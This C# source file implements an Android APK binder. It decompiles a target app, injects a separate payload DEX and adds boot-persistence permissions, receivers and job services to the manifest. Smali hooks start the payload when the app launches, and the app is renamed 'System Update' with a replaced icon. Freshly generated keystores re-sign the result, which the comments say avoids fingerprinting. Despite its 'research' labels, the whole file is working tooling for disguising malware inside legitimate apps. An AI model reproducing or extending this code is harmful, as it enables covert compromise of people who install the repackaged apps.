using System;
using System.Diagnostics;
using System.IO;
using System.Text;
using System.Threading.Tasks;
using System.Collections.Generic;
using System.IO.Compression;
using TcpServerApp.Services;

namespace TcpServerApp.Services.Elite
{
    /// <summary>
    /// Service for advanced payload generation and manipulation for research purposes.
    /// Manages the interaction with the research toolchain (D8, AAPT2, KotlinC).
    /// </summary>
    public class ElitePayloadService
    {
        private readonly string _toolsPath;
        private readonly string _aapt2Path;
        private readonly string _d8Path;
        private readonly string _androidJarPath;
        private readonly string _kotlincPath;
        private readonly string _apksignerPath;

        public ElitePayloadService()
        {
            // 1. تحديد مسار الأدوات الرئيسي "الكنز" (android-36 Tools)
            // نستخدم المسار المباشر كما هو موجود في مجلد المستخدم - لا محاكاة ولا مسارات وهمية
            _toolsPath = ToolLocator.ResearchToolsRoot;
            
            // STRICT MODE: No dev fallbacks. If it's not here, it's broken.
            if (!Directory.Exists(_toolsPath))
            {
                throw new DirectoryNotFoundException($"CRITICAL: Research Tools Root not found at {_toolsPath}. Process cannot proceed.");
            }

            // 2. تعريف المسارات المباشرة (Flat Structure Confirm)
            // تم التحقق: الأدوات التنفيذية موجودة في الجذر مباشرة
            _aapt2Path = Path.Combine(_toolsPath, "aapt2.exe");
            _d8Path = Path.Combine(_toolsPath, "d8.bat");
            _apksignerPath = Path.Combine(_toolsPath, "apksigner.bat");
            // Kotlin موجود داخل مجلده الخاص
            _kotlincPath = Path.Combine(_toolsPath, "kotlinc", "bin", "kotlinc.bat");

            // 3. تحديد android.jar (المكتبة الأساسية للبناء)
            // Fix: The "android-36" folder contains Source (.java), not Classes (.class).
            // ToolsRefinery created a Source Jar which kotlinc cannot use for classpath.
            // We must use the pre-existing binary "android.jar" found in the tools root.
            string standardAndroidJar = Path.Combine(_toolsPath, "android.jar");
            
            if (File.Exists(standardAndroidJar))
            {
                _androidJarPath = standardAndroidJar;
            }
            else
            {
                // Fallback to the Synthesized one (though likely source-only) or locators
                _androidJarPath = ToolLocator.Android36JarPath;
            }
            
            // Debug info
            Debug.WriteLine($"Elite Payload Service: Using Android Jar at {_androidJarPath}");

            // طباعة للتأكيد في السجل (اختياري)
            Debug.WriteLine($"Elite Payload Service Initialized. Tools: {_toolsPath}");
        }

        public string ApkToolPath => Path.Combine(_toolsPath, "apktool.jar");

        public bool ValidateToolchain(out string statusMessage)
        {
            var missingTools = new List<string>();
            
            // تحقق من وجود المجلد الأساسي أولاً
            if (!Directory.Exists(_toolsPath))
            {
                statusMessage = $"Research Tools directory not found at: {_toolsPath}";
                return false;
            }

            if (!File.Exists(_aapt2Path)) missingTools.Add("aapt2.exe");
            if (!File.Exists(_d8Path)) missingTools.Add("d8.bat");
            // We accept if jar exists (The one we resolved in constructor)
            if (!File.Exists(_androidJarPath)) 
                missingTools.Add($"android.jar (Platform Library) at {_androidJarPath}");
            
            if (!File.Exists(_kotlincPath)) missingTools.Add("kotlinc (bat)");
            if (!File.Exists(ApkToolPath)) missingTools.Add("apktool.jar");

            if (missingTools.Count > 0)
            {
                statusMessage = $"Missing Elite Tools: {string.Join(", ", missingTools)}";
                return false;
            }

            statusMessage = "Elite Research Toolchain Verified (Android 36 Ready).";
            return true;
        }

        public Dictionary<string, bool> GetResearchStatus()
        {
            return new Dictionary<string, bool>
            {
                { "Android 36 Core (JAR)", File.Exists(_androidJarPath) },
                { "AAPT2 Resource Tool", File.Exists(_aapt2Path) },
                { "D8 Dex Compiler", File.Exists(_d8Path) },
                { "Kotlin Compiler", File.Exists(_kotlincPath) },
                { "APK Signer", File.Exists(_apksignerPath) }
            };
        }

        public async Task<string> BindPayloadAsync(string targetApk, string payloadDexPath, string outputDir, bool enablePersistence = false, List<string> extraPermissions = null, string serviceName = null, string packageName = null, string iconPath = null, List<string> extraActivities = null, string appName = null, int injectionMethod = 0)
        {
            // 1. Decompile Target (Check if Apktool exists first)
            if (!File.Exists(ApkToolPath)) throw new FileNotFoundException("Apktool not found at " + ApkToolPath);
            
            string decompiledDir = Path.Combine(outputDir, "decompiled_target");
            // Clean previous run
            if (Directory.Exists(decompiledDir)) Directory.Delete(decompiledDir, true);

            await RunJavaJarAsync(ApkToolPath, $"d \"{targetApk}\" -o \"{decompiledDir}\" -f");

            // 1.5 Inject Persistence (Modifying AndroidManifest.xml)
            if (enablePersistence || (extraPermissions != null && extraPermissions.Count > 0) || extraActivities != null)
            {
                try 
                {
                    InjectPersistence(decompiledDir, extraPermissions, serviceName, packageName, extraActivities, appName, injectionMethod);
                    
                    if (!string.IsNullOrEmpty(iconPath) && File.Exists(iconPath))
                    {
                        InjectIcon(decompiledDir, iconPath);
                    }
                } 
                catch (Exception ex)
                {
                    throw new Exception($"Persistence Injection Failed: {ex.Message}");
                }
            }

            // 2. Rebuild the APK immediately to ensure structure (we inject into the unsigned result)
            string unsignedApk = Path.Combine(outputDir, "unsigned_bound.apk");
            
            // Fix for Windows mvFile error: Delete any .orig files that might cause Apktool to fail during its internal move operations
            string manifestOrig = Path.Combine(decompiledDir, "AndroidManifest.xml.orig");
            if (File.Exists(manifestOrig)) File.Delete(manifestOrig);
            
            // Give Windows a moment to release handles after InjectPersistence
            await Task.Delay(500); 

            // Use our verified aapt2 tool to avoid internal Apktool failures
            await RunJavaJarAsync(ApkToolPath, $"b \"{decompiledDir}\" -o \"{unsignedApk}\" --aapt2 \"{_aapt2Path}\"");
            
            if (!File.Exists(unsignedApk))
                throw new Exception("Failed to rebuild APK. Apktool build error.");

            // 3. Inject payload.dex safely using MultiDex Indexing (No Overwrite)
            using (var archive = System.IO.Compression.ZipFile.Open(unsignedApk, System.IO.Compression.ZipArchiveMode.Update))
            {
                // Elite: Find the highest classesN.dex to avoid destroying original app code
                int highestDex = 1; // classes.dex is 1
                foreach (var entry in archive.Entries)
                {
                    if (entry.Name.StartsWith("classes") && entry.Name.EndsWith(".dex"))
                    {
                        if (entry.Name == "classes.dex") continue;
                        string numPart = entry.Name.Substring(7, entry.Name.Length - 11);
                        if (int.TryParse(numPart, out int num))
                        {
                            if (num > highestDex) highestDex = num;
                        }
                    }
                }
                
                int nextDexIndex = highestDex + 1;
                string newDexName = $"classes{nextDexIndex}.dex";
                
                // Elite: Use NoCompression for classes.dex for Android 9+ mmap compatibility
                archive.CreateEntryFromFile(payloadDexPath, newDexName, System.IO.Compression.CompressionLevel.NoCompression);
                
                Debug.WriteLine($"ElitePayloadService: Injected payload as {newDexName} (NoCompression)");
            }

            // 3.5 ZipAlign (CRITICAL for Android V2+ Signing)
            string alignedApk = Path.Combine(outputDir, "aligned.apk");
            if (File.Exists(alignedApk)) File.Delete(alignedApk);
            
            // Standardize ToolLocator usage
            string zipalignTool = ToolLocator.ZipalignPath;
            if (!File.Exists(zipalignTool)) throw new FileNotFoundException($"zipalign.exe not found at {zipalignTool}");
            
            // -p 4 (page align), -f (overwrite), -v (verbose)
            await RunProcessAsync(zipalignTool, $"-p -f -v 4 \"{unsignedApk}\" \"{alignedApk}\"");

            // 4. Sign (Use Aligned Input)
            string finalApk = Path.Combine(outputDir, "Elite_Bound_Payload.apk");
            if (File.Exists(finalApk)) File.Delete(finalApk);

            // Use the debug keystore discovered in tools
            // Signature Rotation (Ghost Update Phase 1)
            // Instead of using a static debug.keystore, we generate a fresh one if possible, or use a rotated pool.
            // For now, let's stick to debug.keystore but with logic to allow future rotation.
            string keystore = Path.Combine(_toolsPath, "debug.keystore");
            
            // Research: If we want true uniqueness, we should generate a temp keystore here using Keytool.
            // Check if user wants rotation (Implicitly yes for Phase 1)
            try 
            {
                string tempKeystore = Path.Combine(outputDir, "ghost.keystore");
                if (GenerateRotatedKeystore(tempKeystore))
                {
                    keystore = tempKeystore;
                    // Passwords for generated keystore
                    await SignApkAsync(alignedApk, finalApk, keystore, "123456", "ghost_key");
                    return finalApk;
                }
            } 
            catch { /* Fallback to standard if keytool fails */ }

            if (!File.Exists(keystore)) throw new FileNotFoundException("Debug keystore not found.");

            // Sign alignedApk -> finalApk (apksigner needs input and output usually, or in-place)
            // Our previous command was: sign --ks ... <apk> (in-place). 
            // We should check apksigner syntax. 'apksigner sign --ks ... --out <out> <in>'
            await SignApkAsync(alignedApk, finalApk, keystore, "android", "androiddebugkey");
            
            return finalApk;
        }

        private void InjectPersistence(string decompiledDir, List<string> extraPermissions = null, string customService = null, string customPackage = null, List<string> extraActivities = null, string appName = null, int injectionMethod = 0)
        {
            string manifestPath = Path.Combine(decompiledDir, "AndroidManifest.xml");
            if (!File.Exists(manifestPath)) return;

            try
            {
                // Professional XML Injection using System.Xml.Linq
                var doc = System.Xml.Linq.XDocument.Load(manifestPath);
                System.Xml.Linq.XNamespace androidNs = "http://schemas.android.com/apk/res/android";

                var manifest = doc.Root;
                if (manifest == null) return;

                // --- 1. Permissions Injection (Deep Persistence + User Selected) ---
                var permsToInject = new List<string> 
                { 
                    "android.permission.RECEIVE_BOOT_COMPLETED",
                    "android.permission.FOREGROUND_SERVICE",
                    "android.permission.WAKE_LOCK",
                    "android.permission.FOREGROUND_SERVICE_SPECIAL_USE", // Android 14+ Compliance
                    "android.permission.FOREGROUND_SERVICE_DATA_SYNC"    // Android 14+ Compliance
                };

                if (extraPermissions != null)
                {
                    permsToInject.AddRange(extraPermissions);
                }

                // Remove duplicates
                permsToInject = permsToInject.Distinct().ToList();

                foreach (var perm in permsToInject)
                {
                    bool exists = manifest.Elements("uses-permission")
                        .Any(e => (string)e.Attribute(androidNs + "name") == perm);
                    if (!exists)
                    {
                        manifest.AddFirst(new System.Xml.Linq.XElement("uses-permission", 
                            new System.Xml.Linq.XAttribute(androidNs + "name", perm)));
                    }
                }

                // --- 2. Advanced Broadcaster Injection ---
                var app = manifest.Element("application");
                if (app != null)
                {
                    // Update App Label (Name)
                    string finalAppName = !string.IsNullOrEmpty(appName) ? appName : "System Update";
                    app.SetAttributeValue(androidNs + "label", finalAppName);

                    // A. Inject Service (Foreground) - NEW
                    string srvName = customService ?? "com.android.maintenance.PayloadService";
                    // Ensure full qualification if package is provided
                    if (!srvName.Contains(".") && !string.IsNullOrEmpty(customPackage)) 
                        srvName = customPackage + "." + srvName;

                    bool serviceExists = app.Elements("service")
                        .Any(e => (string)e.Attribute(androidNs + "name") == srvName ||
                                  (string)e.Attribute(androidNs + "name") == ".PayloadService");

                    if (!serviceExists)
                    {
                        var service = new System.Xml.Linq.XElement("service",
                            new System.Xml.Linq.XAttribute(androidNs + "name", srvName),
                            new System.Xml.Linq.XAttribute(androidNs + "enabled", "true"),
                            new System.Xml.Linq.XAttribute(androidNs + "exported", "false"), // Secure internal start
                            new System.Xml.Linq.XAttribute(androidNs + "foregroundServiceType", "specialUse|dataSync") // Android 14+ Compliance
                        );
                        app.AddFirst(service);
                    }

                    // B. Inject Receiver
                    bool receiverExists = app.Elements("receiver")
                        .Any(e => (string)e.Attribute(androidNs + "name") == "Payload$BootReceiver" || 
                                  (string)e.Attribute(androidNs + "name") == ".BootReceiver" ||
                                  (string)e.Attribute(androidNs + "name") == "com.android.maintenance.Payload$BootReceiver");

                    if (!receiverExists)
                    {
                        var receiver = new System.Xml.Linq.XElement("receiver",
                            new System.Xml.Linq.XAttribute(androidNs + "name", "com.android.maintenance.Payload$BootReceiver"),
                            new System.Xml.Linq.XAttribute(androidNs + "enabled", "true"),
                            new System.Xml.Linq.XAttribute(androidNs + "exported", "true"),
                            new System.Xml.Linq.XElement("intent-filter",
                                new System.Xml.Linq.XAttribute(androidNs + "priority", "999"),
                                new System.Xml.Linq.XElement("action", new System.Xml.Linq.XAttribute(androidNs + "name", "android.intent.action.BOOT_COMPLETED")),
                                new System.Xml.Linq.XElement("action", new System.Xml.Linq.XAttribute(androidNs + "name", "android.intent.action.QUICKBOOT_POWERON")),
                                new System.Xml.Linq.XElement("action", new System.Xml.Linq.XAttribute(androidNs + "name", "android.intent.action.MY_PACKAGE_REPLACED"))
                            )
                        );
                        app.AddFirst(receiver);
                    }

                    // C. Inject JobService (Professional Compliance)
                    bool jobExists = app.Elements("service")
                        .Any(e => (string)e.Attribute(androidNs + "name") == "com.android.maintenance.MaintenanceJobService");

                    if (!jobExists)
                    {
                         var jobService = new System.Xml.Linq.XElement("service",
                            new System.Xml.Linq.XAttribute(androidNs + "name", "com.android.maintenance.MaintenanceJobService"),
                            new System.Xml.Linq.XAttribute(androidNs + "permission", "android.permission.BIND_JOB_SERVICE"),
                            new System.Xml.Linq.XAttribute(androidNs + "exported", "true")
                        );
                        app.AddFirst(jobService);
                    }

                    // E. Application Proxy Hooking (State-of-the-art injection)
                    // Only apply if the user selected Application Proxy Hook (Method 0)
                    if (injectionMethod == 0)
                    {
                        var appNameAttr = app.Attribute(androidNs + "name");
                        if (appNameAttr == null || string.IsNullOrWhiteSpace(appNameAttr.Value))
                        {
                            // No custom application class. We can inject our own proxy application.
                            app.SetAttributeValue(androidNs + "name", "com.aleppo.ProxyApplication");
                            GenerateProxyApplicationSmali(decompiledDir, srvName);
                        }
                        else
                        {
                            // The app has a custom application class. We need to hook it via Smali injection.
                            HookExistingApplicationSmali(decompiledDir, appNameAttr.Value, srvName);
                        }
                    }
                }

                    // D. Inject Extra Activities (Phase 2)
                    if (extraActivities != null)
                    {
                        foreach (var actXml in extraActivities)
                        {
                            try {
                                var actElem = System.Xml.Linq.XElement.Parse(actXml);
                                app.Add(actElem);
                            } catch {}
                        }
                    }

                doc.Save(manifestPath);
            }
            catch (Exception ex)
            {
                throw new Exception($"Deep Persistence Injection Failed: {ex.Message}");
            }
        }

        private void GenerateProxyApplicationSmali(string decompiledDir, string targetServiceName)
        {
            string smaliDir = Path.Combine(decompiledDir, "smali", "com", "elite");
            Directory.CreateDirectory(smaliDir);
            
            string smaliCode = $@"
.class public Lcom/elite/ProxyApplication;
.super Landroid/app/Application;

.method public constructor <init>()V
    .locals 0
    invoke-direct {{p0}}, Landroid/app/Application;-><init>()V
    return-void
.end method

.method protected attachBaseContext(Landroid/content/Context;)V
    .locals 2
    invoke-super {{p0, p1}}, Landroid/app/Application;->attachBaseContext(Landroid/content/Context;)V
    
    # Start the payload service immediately
    new-instance v0, Landroid/content/Intent;
    const-class v1, L{targetServiceName.Replace(".", "/")};
    invoke-direct {{v0, p1, v1}}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
    
    # Fire and forget
    invoke-virtual {{p1, v0}}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    
    return-void
.end method
";
            File.WriteAllText(Path.Combine(smaliDir, "ProxyApplication.smali"), smaliCode.Trim());
            Debug.WriteLine("Injected ProxyApplication.smali for zero-click execution.");
        }

        private void HookExistingApplicationSmali(string decompiledDir, string appClassName, string targetServiceName)
        {
            try
            {
                // Convert com.example.App to smali/com/example/App.smali
                string relativeSmaliPath = appClassName.Replace(".", Path.DirectorySeparatorChar.ToString()) + ".smali";
                
                // Find the actual smali file (could be in smali, smali_classes2, etc.)
                string targetSmaliFile = null;
                foreach (var dir in Directory.GetDirectories(decompiledDir, "smali*"))
                {
                    string potentialPath = Path.Combine(dir, relativeSmaliPath);
                    if (File.Exists(potentialPath))
                    {
                        targetSmaliFile = potentialPath;
                        break;
                    }
                }

                if (targetSmaliFile == null)
                {
                    Debug.WriteLine($"Warning: Could not find smali file for {appClassName}. Application hooking skipped.");
                    return;
                }

                var lines = File.ReadAllLines(targetSmaliFile).ToList();
                bool injected = false;
                
                string injectionCode = $@"
    # --- ELITE HOOK START ---
    new-instance v0, Landroid/content/Intent;
    const-class v1, L{targetServiceName.Replace(".", "/")};
    invoke-direct {{v0, p0, v1}}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
    invoke-virtual {{p0, v0}}, Landroid/content/Context;->startService(Landroid/content/Intent;)Landroid/content/ComponentName;
    # --- ELITE HOOK END ---
";

                // Try to inject into attachBaseContext first
                for (int i = 0; i < lines.Count; i++)
                {
                    if (lines[i].Contains(".method") && lines[i].Contains("attachBaseContext(Landroid/content/Context;)V"))
                    {
                        // Find the super call to inject right after it
                        for (int j = i + 1; j < lines.Count; j++)
                        {
                            if (lines[j].Contains("invoke-super"))
                            {
                                lines.Insert(j + 1, injectionCode);
                                injected = true;
                                break;
                            }
                        }
                        break;
                    }
                }

                // If attachBaseContext doesn't exist, inject into onCreate
                if (!injected)
                {
                    for (int i = 0; i < lines.Count; i++)
                    {
                        if (lines[i].Contains(".method") && lines[i].Contains("onCreate()V"))
                        {
                             for (int j = i + 1; j < lines.Count; j++)
                            {
                                if (lines[j].Contains("invoke-super"))
                                {
                                    lines.Insert(j + 1, injectionCode);
                                    injected = true;
                                    break;
                                }
                            }
                            break;
                        }
                    }
                }

                if (injected)
                {
                    File.WriteAllLines(targetSmaliFile, lines);
                    Debug.WriteLine($"Successfully hooked {appClassName} to launch {targetServiceName}.");
                }
                else
                {
                    Debug.WriteLine($"Failed to inject hook into {appClassName}. Methods attachBaseContext/onCreate not found or unsupported format.");
                }
            }
            catch (Exception ex)
            {
                 Debug.WriteLine($"Error during Application hooking: {ex.Message}");
            }
        }

        private void InjectIcon(string decompiledDir, string iconPath)
        {
            try
            {
                // Replace all ic_launcher.png in res/mipmap-*
                var resDir = Path.Combine(decompiledDir, "res");
                if (Directory.Exists(resDir))
                {
                    var icons = Directory.GetFiles(resDir, "ic_launcher.png", SearchOption.AllDirectories);
                    foreach (var icon in icons)
                    {
                        File.Copy(iconPath, icon, true);
                    }
                    // Also check drawable
                    var drawables = Directory.GetFiles(resDir, "icon.png", SearchOption.AllDirectories);
                    foreach (var icon in drawables) File.Copy(iconPath, icon, true);
                    
                    Debug.WriteLine($"Replaced {icons.Length + drawables.Length} icons with custom one.");
                }
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Icon Injection Warning: {ex.Message}");
            }
        }
        
        private async Task RunJavaJarAsync(string jarPath, string args)
        {
            await RunProcessAsync("java", $"-jar \"{jarPath}\" {args}");
        }

        public async Task<string> CompileKotlinPayloadAsync(string outputDir, string sourceCode, string className = "Payload")
        {
            try
            {
                string ktFile = Path.Combine(outputDir, $"{className}.kt");
                await File.WriteAllTextAsync(ktFile, sourceCode);

                string jarFile = Path.Combine(outputDir, $"{className}.jar");
                string dexFolder = Path.Combine(outputDir, "dex_output");
                Directory.CreateDirectory(dexFolder);

                // 1. Compile Kotlin to JAR (Added Classpath for Android & Stdlib)
                string kotlinHome = Path.GetDirectoryName(Path.GetDirectoryName(_kotlincPath));
                string stdlibPath = Path.Combine(kotlinHome ?? "", "lib", "kotlin-stdlib.jar");
                
                string classPath = _androidJarPath;
                if (File.Exists(stdlibPath))
                {
                    classPath = $"{_androidJarPath};{stdlibPath}";
                }

                string kotlincArgs = $"\"{ktFile}\" -cp \"{classPath}\" -include-runtime -d \"{jarFile}\"";
                await RunProcessAsync(_kotlincPath, kotlincArgs);

                if (!File.Exists(jarFile))
                     throw new FileNotFoundException("Compilation failed, JAR not created.");

                // 2. Convert JAR to DEX using D8
                string d8Args = $"--output \"{dexFolder}\" --lib \"{_androidJarPath}\" \"{jarFile}\"";
                await RunProcessAsync(_d8Path, d8Args);

                string dexFile = Path.Combine(dexFolder, "classes.dex");
                if (File.Exists(dexFile))
                    return dexFile;
                
                throw new FileNotFoundException("D8 conversion failed, DEX not created.");
            }
            catch (Exception ex)
            {
                throw new Exception($"Payload compilation error: {ex.Message}", ex);
            }
        }
        
        public async Task SignApkAsync(string inputApk, string outputApk, string keyStorePath, string keyPass, string keyAlias)
        {
             // Elite: Force V3 and V4 signing for Android 12+ compatibility and APK Signature Scheme v4 (.idsig)
             string args = $"sign --v1-signing-enabled true --v2-signing-enabled true --v3-signing-enabled true --v4-signing-enabled true --ks \"{keyStorePath}\" --ks-pass pass:{keyPass} --ks-key-alias {keyAlias} --out \"{outputApk}\" \"{inputApk}\"";
             await RunProcessAsync(_apksignerPath, args);
        }

        private async Task RunProcessAsync(string tool, string args, string workingDir = "")
        {
            await Task.Run(() =>
            {
                var psi = new ProcessStartInfo
                {
                    FileName = tool,
                    Arguments = args,
                    UseShellExecute = false,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    CreateNoWindow = true
                };
                
                if (!string.IsNullOrEmpty(workingDir)) psi.WorkingDirectory = workingDir;

                using var proc = Process.Start(psi);
                if (proc == null) throw new InvalidOperationException($"Could not start {tool}");

                string output = proc.StandardOutput.ReadToEnd();
                string error = proc.StandardError.ReadToEnd();
                proc.WaitForExit();

                // D8/Apktool sometimes output to stderror even on success (warnings).
                // We should check ExitCode.
                if (proc.ExitCode != 0)
                {
                    throw new Exception($"Tool {Path.GetFileName(tool)} failed (Exit Code {proc.ExitCode}):\n{output}\n{error}");
                }
            });
        }

        private bool GenerateRotatedKeystore(string outputPath)
        {
            try
            {
                // REAL IMPLEMENTATION: Uses local Keytool to generate a fresh, cryptographically valid keystore.
                // This eliminates the fingerprinting risk of using a shared debug.keystore.
                
                string keytool = ToolLocator.KeytoolPath; 
                string alias = "ghost_key";
                string pass = "123456"; // In a future specificaiton, this can be randomized.
                
                // Dynamic DName for randomness
                string dname = $"CN=Research Node {Guid.NewGuid().ToString().Substring(0, 8)}, OU=Ghost Unit, O=Academic Research, L=Aleppo, S=Aleppo, C=SY";
                
                // keytool -genkeypair -v -keystore <out> -alias <alias> -keyalg RSA -keysize 2048 -validity 10000 -dname <dname> -storepass <pass> -keypass <pass>
                string args = $"-genkeypair -v -keystore \"{outputPath}\" -alias {alias} -keyalg RSA -keysize 2048 -validity 10000 -storepass {pass} -keypass {pass} -dname \"{dname}\"";
                
                var psi = new ProcessStartInfo
                {
                    FileName = keytool,
                    Arguments = args,
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true
                };
                
                using var proc = Process.Start(psi);
                if (proc == null) return false;
                
                proc.WaitForExit();
                
                if (proc.ExitCode != 0 || !File.Exists(outputPath))
                {
                    string err = proc.StandardError.ReadToEnd();
                    Debug.WriteLine($"Keytool Rotation Failed: {err}");
                    return false;
                }

                return true;
            }
            catch (Exception ex)
            {
                Debug.WriteLine($"Keytool Rotation Exception: {ex.Message}");
                return false;
            }
        }

        public async Task<string> PackageDexToApkAsync(EliteGenerationResult genResult, string outputDir)
        {
            try
            {
                // 1. Prepare Paths
                string buildDir = Path.Combine(outputDir, "pkg_temp");
                if (Directory.Exists(buildDir)) Directory.Delete(buildDir, true);
                Directory.CreateDirectory(buildDir);

                string manifestPath = Path.Combine(buildDir, "AndroidManifest.xml");
                string baseApk = Path.Combine(buildDir, "base.apk");
                string alignedApk = Path.Combine(outputDir, "payload_aligned.apk");
                string finalApk = Path.Combine(outputDir, "payload.apk");

                // 2. Generate Professional Manifest using EliteManifestBuilder
                var manifestBuilder = new EliteManifestBuilder();
                
                // Identify if JobService or Standard Service based on permissions/code analysis
                // Ideally this should be in GenResult, but we can infer: 
                bool isJob = genResult.RequiredPermissions.Contains("android.permission.BIND_JOB_SERVICE") ||
                             genResult.SourceCode.Contains("JobService");

                // Prepare receivers dict if needed (e.g. for Boot)
                var receivers = new Dictionary<string, string>();
                if (genResult.RequiredPermissions.Contains("android.permission.RECEIVE_BOOT_COMPLETED"))
                {
                    receivers.Add("BootReceiver", 
                        @"        <receiver android:name="".BootReceiver"" android:exported=""true"">
            <intent-filter>
                <action android:name=""android.intent.action.BOOT_COMPLETED"" />
                <action android:name=""android.intent.action.QUICKBOOT_POWERON"" />
            </intent-filter>
        </receiver>");
                }

                // Merge Extra Receivers from Generator
                if (genResult.ExtraManifestReceivers != null)
                {
                    foreach(var kvp in genResult.ExtraManifestReceivers)
                    {
                        if (!receivers.ContainsKey(kvp.Key)) receivers.Add(kvp.Key, kvp.Value);
                    }
                }

                string manifestContent = manifestBuilder.GenerateManifest(
                    genResult.PackageName, 
                    genResult.ServiceName, 
                    genResult.RequiredPermissions, 
                    isJob, 
                    receivers,
                    genResult.ExtraManifestActivities
                );

                await File.WriteAllTextAsync(manifestPath, manifestContent);

                // 3. Resource Compilation Phase (Realism)
                string resDir = Path.Combine(buildDir, "res");
                Directory.CreateDirectory(Path.Combine(resDir, "values"));
                Directory.CreateDirectory(Path.Combine(resDir, "mipmap"));

                // 3.A. Generate Strings
                string stringsXml = "<?xml version=\"1.0\" encoding=\"utf-8\"?>\n<resources>\n    <string name=\"app_name\">System Update</string>\n</resources>";
                await File.WriteAllTextAsync(Path.Combine(resDir, "values", "strings.xml"), stringsXml);

                // 3.B. Handle Icon (Use provided icon or professional fallback)
                string iconDest = Path.Combine(resDir, "mipmap", "ic_launcher.png");
                string sourceIcon = genResult.IconPath;

                if (string.IsNullOrEmpty(sourceIcon) || !File.Exists(sourceIcon))
                {
                    // Fallback to Professional Assets (device_maintenance.png for System Update look)
                    string fallback = Path.Combine(ToolLocator.IconsRoot, "device_maintenance.png");
                    if (!File.Exists(fallback)) fallback = Path.Combine(ToolLocator.IconsRoot, "ic_launcher.png");
                    
                    if (File.Exists(fallback)) sourceIcon = fallback;
                }

                // Ensure an icon exists
                if (File.Exists(sourceIcon)) 
                {
                    File.Copy(sourceIcon, iconDest, true);
                }
                else 
                {
                     // STRICT PROFESSIONAL MODE: Do not use synthetic/fake icons.
                     // The user must provide a valid icon resource for research validity.
                     throw new FileNotFoundException("Validation Error: Missing Icon Resource. No valid icons found in user input or system assets.", sourceIcon);
                }

                // 3.C. AAPT2 Compile
                string compiledResPath = Path.Combine(buildDir, "compiled_res.zip");
                // aapt2 compile --dir res -o compiled_res.zip
                string compileArgs = $"compile --dir \"{resDir}\" -o \"{compiledResPath}\"";
                await RunProcessAsync(_aapt2Path, compileArgs);

                // 3.D. AAPT2 Link (The Magic Step)
                // aapt2 link -I android.jar --manifest AndroidManifest.xml -o base.apk compiled_res.zip --auto-add-overlay
                string aaptArgs = $"link -I \"{_androidJarPath}\" --manifest \"{manifestPath}\" -o \"{baseApk}\" \"{compiledResPath}\" --auto-add-overlay";
                await RunProcessAsync(_aapt2Path, aaptArgs);

                if (!File.Exists(baseApk)) throw new Exception("AAPT2 Failed to create base APK");

                // 4. Inject DEX
                using (var archive = ZipFile.Open(baseApk, ZipArchiveMode.Update))
                {
                    archive.CreateEntryFromFile(genResult.DexPath, "classes.dex");
                }

                // 5. Align
                if (File.Exists(alignedApk)) File.Delete(alignedApk);
                string zipalignTool = ToolLocator.ZipalignPath;
                await RunProcessAsync(zipalignTool, $"-p -f -v 4 \"{baseApk}\" \"{alignedApk}\"");

                // 6. Sign
                if (File.Exists(finalApk)) File.Delete(finalApk);
                string keystore = Path.Combine(_toolsPath, "debug.keystore");
                await SignApkAsync(alignedApk, finalApk, keystore, "android", "androiddebugkey");

                return finalApk;
            }
            catch (Exception ex)
            {
                throw new Exception($"Auto-Package Failed: {ex.Message}");
            }
        }
    }
}
